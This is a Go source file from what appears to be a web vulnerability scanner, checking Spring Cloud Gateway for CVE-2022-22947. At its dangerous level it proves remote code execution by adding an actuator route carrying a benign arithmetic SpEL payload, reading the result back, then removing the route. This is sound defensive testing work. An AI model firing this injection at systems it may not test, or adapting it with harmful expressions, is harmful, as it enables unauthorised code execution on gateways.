package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SpringCloudGateway{}) }

const ruleSCGSpEL = "app.spring-cloud-gateway.cve-2022-22947"

// SpringCloudGateway checks Spring Cloud Gateway for CVE-2022-22947
// (before 3.1.1 and 3.0.7): routes added through the gateway actuator
// evaluate SpEL in their filters with full access to Java, so anyone who
// reaches an exposed actuator runs code on the gateway. Exploited widely
// since March 2022.
//
// Finding the actuator's routes list (/actuator/gateway/routes) is only a
// note at lower levels: the proof changes the gateway's routes, so it runs
// at --level dangerous. It adds a route matching only a random path, whose
// AddResponseHeader filter's value is
// #{T(java.lang.Math).multiplyExact(a, b)}, refreshes the routes, reads
// the route back (the product in its filter means the SpEL ran; fixed
// releases evaluate with a SimpleEvaluationContext that has no T(), and
// don't load the route), then deletes it and refreshes again. Validated on
// 3.1.0 and 3.1.1 in test/labs/spring-cloud-gateway.
type SpringCloudGateway struct{}

func (SpringCloudGateway) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.spring-cloud-gateway",
		Name: "Spring Cloud Gateway actuator SpEL injection (CVE-2022-22947)",
		Description: "Looks for the gateway actuator's routes list (a note); the proof, which changes the routes, " +
			"runs at --level dangerous.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Dangerous, Adds: "Proves execution: adds a route (matching only a " +
			"random path) whose filter computes a product through T(java.lang.Math), refreshes the routes, reads it " +
			"back, then deletes it and refreshes again."}},
		Tags:  []string{"apps", "spring", "java", "rce"},
		Rules: []string{ruleSCGSpEL},
	}
}

func (SpringCloudGateway) Run(ctx context.Context, env *engine.Env) error {
	base := env.Target.ResolveReference(&url.URL{Path: "/actuator/gateway/"})
	routesURL := base.ResolveReference(&url.URL{Path: "routes"}).String()
	ex, err := env.HTTP.Get(ctx, routesURL)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`"route_id"`)) {
		return nil
	}
	if !env.Allows(engine.Dangerous) {
		env.Note("Spring Cloud Gateway's actuator lists its routes at " + routesURL +
			"; CVE-2022-22947 (SpEL in added routes) is tested only at --level dangerous, as the proof adds and removes a route")
		return nil
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	id := "yawast-" + hex.EncodeToString(m)
	routeURL := base.ResolveReference(&url.URL{Path: "routes/" + id}).String()
	refreshURL := base.ResolveReference(&url.URL{Path: "refresh"}).String()
	send := func(method, u string, body []byte) {
		req, err := http.NewRequestWithContext(context.WithoutCancel(ctx), method, u, bytes.NewReader(body))
		if err != nil {
			return
		}
		if body != nil {
			req.Header.Set("Content-Type", "application/json")
		}
		_, _ = env.HTTP.Do(req)
	}
	a, b := airflowFactor(), airflowFactor()
	spel := fmt.Sprintf("#{T(java.lang.Math).multiplyExact(%d,%d)}", a, b)
	route, _ := json.Marshal(map[string]any{
		"id":         id,
		"uri":        "http://127.0.0.1:1",
		"predicates": []any{map[string]any{"name": "Path", "args": map[string]string{"_genkey_0": "/" + id + "-never"}}},
		"filters":    []any{map[string]any{"name": "AddResponseHeader", "args": map[string]string{"name": "X-Yawast", "value": spel}}},
	})
	send(http.MethodPost, routeURL, route)
	defer func() { // always take the route back out
		send(http.MethodDelete, routeURL, nil)
		send(http.MethodPost, refreshURL, nil)
	}()
	send(http.MethodPost, refreshURL, nil)
	got, err := env.HTTP.Get(ctx, routeURL)
	want := "X-Yawast = '" + strconv.FormatInt(a*b, 10) + "'"
	if err != nil || !bytes.Contains(got.Body, []byte(want)) {
		return nil
	}
	ev := got.Evidence()
	ev.Payload = spel
	ev.Highlight = want
	ev.Data = map[string]string{"route": id, "shown": fmt.Sprintf(
		"a route added through the actuator with the filter value %s read back as the product (%d); the route was then deleted", spel, a*b)}
	env.Emit(finding.Finding{RuleID: ruleSCGSpEL, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: routeURL, Method: http.MethodPost, Parameter: "filters", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
